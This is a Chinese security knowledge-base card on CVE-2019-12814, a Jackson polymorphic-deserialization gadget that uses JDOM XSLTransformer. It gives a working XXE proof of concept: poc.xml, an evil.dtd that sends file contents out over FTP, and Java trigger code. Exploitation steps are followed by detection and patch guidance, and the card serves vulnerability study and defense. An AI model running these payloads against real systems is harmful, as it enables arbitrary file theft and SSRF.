---
id: web-java-deser-jackson-jdom-xsltransformer-xxe
title: Jackson 2.x–2.9.9 多态反序列化 JDOM XSLTransformer：String 构造器当作 XSL 样式表 systemId，XSLT 编译期 XXE 读取任意文件并 FTP 外带（CVE-2019-12814）
type: scenario
domain: web
path: web/java/deserialization/jackson
technique: jackson-default-typing-jdom-xsltransformer-xxe
tags:
- java
- jackson
- jackson-databind
- deserialization
- polymorphic
- enabledefaulttyping
- jdom
- jdom2
- xsltransformer
- xxe
- file-read
- ssrf
- ftp-oob
cve:
- CVE-2019-12814
severity: high
confidence: high
status: verified
affected_versions: jackson-databind 2.x ~ 2.9.9（原文影响范围）
created: '2026-11-22'
updated: '2026-12-09'
verification:
  verified_by: verifier-V1012
  verified_at: '2026-12-09T22:02:22+08:00'
  notes: '已对照原文与 19/19 张截图核对：03/18 FTP 日志显示 CWD/RETR This is a Simple Test.（与 hello.txt 内容一致，盲 XXE FTP 外带成立）、05 同时可见 HTTP GET poc.xml/evil.dtd 与 XSLTC CompilerException、06-17 调试链 UntypedObjectDeserializer.deserializeWithType case5→AsArrayTypeDeserializer→BeanDeserializerBase.deserializeFromString→StdValueInstantiator.createFromString→AnnotatedConstructor.call1→XSLTransformer(String stylesheetSystemId)→new StreamSource→TransformerFactoryImpl.newTemplates→XSLTC.compile→Parser.parse→SAXParser(仅 namespace/FEATURE_SECURE_PROCESSING，无 XXE 防护)逐帧一致、19 为 release-notes #2341 Block class for CVE-2019-12814 与 SubTypeValidator 增加 org.jdom/org.jdom2.transform.XSLTransformer 的 diff；PoC、evil.dtd、依赖版本 jdom2 2.0.6、Jackson 2.x~2.9.9 影响范围与商务条件 enableDefaultTyping/JDOM 依赖均一致；关联链接均存在；dedup 候选均为不同 sink 的 Jackson gadget（SpEL/TemplatesImpl/JNDI/JEditorPane SSRF），非同链；dup-scan 不涉及本卡；未执行 PoC'
url: /docs/web/java/deserialization/jackson/web-java-deser-jackson-jdom-xsltransformer-xxe/
draft: false
kb_aliases:
- Jackson XSLTransformer gadget
- JDOM XSLTransformer gadget
- CVE-2019-12814
- Jackson XXE gadget
- XSLTransformer XXE
- org.jdom2.transform.XSLTransformer
- org.jdom.transform.XSLTransformer
---

## 一句话结论

当 jackson-databind 2.x~2.9.9 开启 `enableDefaultTyping()` 且 classpath 存在 JDOM 1.x/2.x 时，提交 `["org.jdom2.transform.XSLTransformer","http://attacker/poc.xml"]` 会把第二个字符串当作 XSL 样式表的 systemId 传给 XSLTransformer 的单 String 构造器，`TransformerFactory.newTemplates()` 在构造期就抓取并解析该 URL；返回带外部 DTD/参数实体的恶意 XML 即可形成盲 XXE，用 `file://` 读取服务器任意文件并经 `ftp://` 把文件内容外带到攻击者 FTP 日志（CVE-2019-12814）。

## 原理

- **Jackson 多态反序列化把字符串交给单 String 构造器**：`mapper.readValue(payload, Object.class)` 且 `enableDefaultTyping()` 时，数组形式 `["类名", 值]` 由 `UntypedObjectDeserializer.deserializeWithType` → `AsArrayTypeDeserializer.deserializeTypedFromAny` 解析；第二项是字符串时最终走 `BeanDeserializerBase.deserializeFromString` → `StdValueInstantiator.createFromString`，此时 `_fromStringCreator` 就是目标类的单 String 构造器（`AnnotatedConstructor`，无需 `@JsonCreator` 注解）→ `call1()` → `Constructor.newInstance(字符串)`。
- **JDOM 构造器把字符串当 systemId 并立即编译**：`org.jdom2.transform.XSLTransformer(String stylesheetSystemId)` 直接 `this(new StreamSource(stylesheetSystemId))`；私有构造 `XSLTransformer(Source)` 中 `TransformerFactory.newInstance().newTemplates(stylesheet)` 立即编译样式表。`StreamSource(String)` 的参数语义是 systemId（URL），不是样式表内容，所以“实例化对象”这一步就产生对任意 URL 的抓取。
- **XSLT 编译器把 URL 内容当 XML 解析**：`TransformerFactoryImpl.newTemplates` → `Util.getInputSource` → `XSLTC.compile` → `Parser.parse` → `SAXParser.parse`。`Parser.parse` 只设置 namespace 特性和可选的 `FEATURE_SECURE_PROCESSING`，没有设置 `disallow-doctype-decl`、`external-general-entities=false`、`external-parameter-entities=false`、`load-external-dtd=false`，因此 DOCTYPE 外部 DTD 与参数实体被正常加载——XXE 发生在“编译样式表”的解析阶段，早于“根元素不是 xsl:stylesheet”导致的 `CompilerException`（报错时外部 DTD/实体已经加载完成）。
- **盲 XXE 外带链**：poc.xml 的内部 DTD 子集声明 `%file`（`file:///c:/hello.txt`）和 `%remote`（攻击者 HTTP 上的 evil.dtd）；evil.dtd 用参数实体 `%ppp` 动态定义 `%send = ftp://127.0.0.1/%file;`；poc.xml 中的 `%send;` 展开后解析器向 FTP 发起连接，Java 的 FTP handler 会把 `%file` 解析出的文件内容拼进 CWD/RETR 命令路径（例如 `CWD This is a Simple Test.`、`RETR This is a Simple Test.`），文件内容出现在攻击者 FTP 服务日志里，完成无回显读取。FTP 路径外带受内容中的空格/换行影响，含换行的长文件会读取不全。
- **同一抓取也可当 SSRF 原语**：只要让 XSLTransformer 的 systemId 指向可控地址（http/ftp/file 等协议由解析器按 URL 处理），不返回合法样式表也能证明目标出网/内网可达。
- **补丁**：jackson-databind issue #2341（CVE-2019-12814）在 `SubTypeValidator` 的 `DEFAULT_NO_DESER_CLASS_NAMES` 加入 `org.jdom.transform.XSLTransformer` 与 `org.jdom2.transform.XSLTransformer`；`BeanDeserializerFactory.createBeanDeserializer` 构建 bean 反序列化器时调用 `_validateSubType` 校验该黑名单，命中即抛 `Illegal type (...) to deserialize`。

## 触发条件

- jackson-databind 2.x ~ 2.9.9（原文影响范围），应用开启 `enableDefaultTyping()`（或等价的 default typing/多态类型入口）并对不可信 JSON 调用 `readValue(..., Object.class)`。
- classpath 存在 JDOM 1.x（`org.jdom.transform.XSLTransformer`）或 JDOM 2.x（`org.jdom2.transform.XSLTransformer`，原文依赖 jdom2 2.0.6）。
- 攻击者可控 JSON；目标可出网访问攻击者 HTTP 服务；FTP 外带还要求目标可连攻击者 FTP 端口。
- 文件读取无回显，需要 OOB 通道（外部 DTD + FTP/HTTP 外带）。

## 利用步骤

1. 在服务器上准备要读取的测试文件（原文用 `c:/hello.txt`）。
2. 在攻击机起 HTTP 服务托管 `poc.xml` 与 `evil.dtd`（原文用 `python -m SimpleHTTPServer 4444`）。
3. 起 FTP 服务接收外带（原文用 IPOP V4.1，21 端口）。
4. 向目标 JSON 入口提交 payload（见 PoC）；Jackson 实例化 XSLTransformer 并抓取 poc.xml。
5. 解析 poc.xml 时加载 evil.dtd、读取 `file://` 目标文件，并以 FTP 请求路径外带；FTP 日志中出现文件内容（原文成功读到 `This is a Simple Test.`）。
6. 替换 `%file` 的路径读取任意目标文件；含换行的文件会因 URL 拼接问题读取不全（原文读 win.ini 即如此）。

## PoC

poc.xml（既是样式表又是 XXE 载体，DTD 必须在根元素之前）：

```xml
<?xml version="1.0" ?>
<!DOCTYPE any[
<!ENTITY % file SYSTEM "file:///c:/hello.txt">
<!ENTITY % remote SYSTEM "http://127.0.0.1:4444/evil.dtd">
%remote;
%send;
]>
<foo></foo>
```

evil.dtd：

```xml
<!ENTITY % ppp "<!ENTITY &#x25; send SYSTEM 'ftp://127.0.0.1/%file;'>">
%ppp;
```

触发：

```java
ObjectMapper mapper = new ObjectMapper();
mapper.enableDefaultTyping();
String payload = "[\"org.jdom2.transform.XSLTransformer\", \"http://127.0.0.1:4444/poc.xml\"]";
mapper.readValue(payload, Object.class);
```

原文实测在 FTP 服务日志中看到被读取文件内容（盲 XXE 外带成功），并伴随 XSLTC 编译报错——报错不影响 XXE 已发生。

## 变体与关联

- JDOM 1.x 变体：类名换成 `org.jdom.transform.XSLTransformer`，单 String 构造器同样把字符串交给 `StreamSource(systemId)`；黑名单修复同时覆盖两个类名。
- systemId 协议变体：http/ftp/file 等由 JAXP 解析器按协议处理；只想证明 SSRF 时把 URL 指向 dnslog/内网地址即可，返回内容是否合法不影响抓取已发生。
- 本链利用的是“编译样式表 XML 时的 XXE”，不是 transform 阶段的 XSLT 扩展函数执行；后者需要真正执行 transform，与本 gadget 的触发点不同。
- 关联：[[web-java-deser-jackson-jeditorpane-setpage-ssrf]]（同为 Jackson default typing 的 SSRF gadget，但 JEditorPane 只能发起连接，不能读文件）；[[web-generic-xxe-soap-parameter-nested-xml-saxbuilder-oob]]（同属 JDOM 生态，入口是 SOAP 参数二次解析，sink 是 SAXBuilder）；[[web-generic-xxe-java-ftp-oob-jdk-version]]（Java XXE FTP 外带的选型与 JDK 版本差异）。

## 检测与防御

- 检测：JSON 中出现 `org.jdom.transform.XSLTransformer`/`org.jdom2.transform.XSLTransformer` 类型名；应用进程向外发起 HTTP/FTP 请求且指向陌生主机；`SubTypeValidator` 的 `Illegal type (...) to deserialize` 异常说明有人在尝试该 gadget。
- 防御：升级 jackson-databind 到包含 issue #2341 黑名单的版本；不要对不可信输入开启 `enableDefaultTyping`，改用 `activateDefaultTyping` + 白名单 `PolymorphicTypeValidator`；业务不需要 JDOM 时移除依赖；JAXP/JDK 层禁用 DTD 与外部实体（`disallow-doctype-decl`、`external-general-entities=false`、`external-parameter-entities=false`、`load-external-dtd=false`，或用 `jdk.xml.accessExternalDTD`/`accessExternalStylesheet` 限制），并限制应用出网。
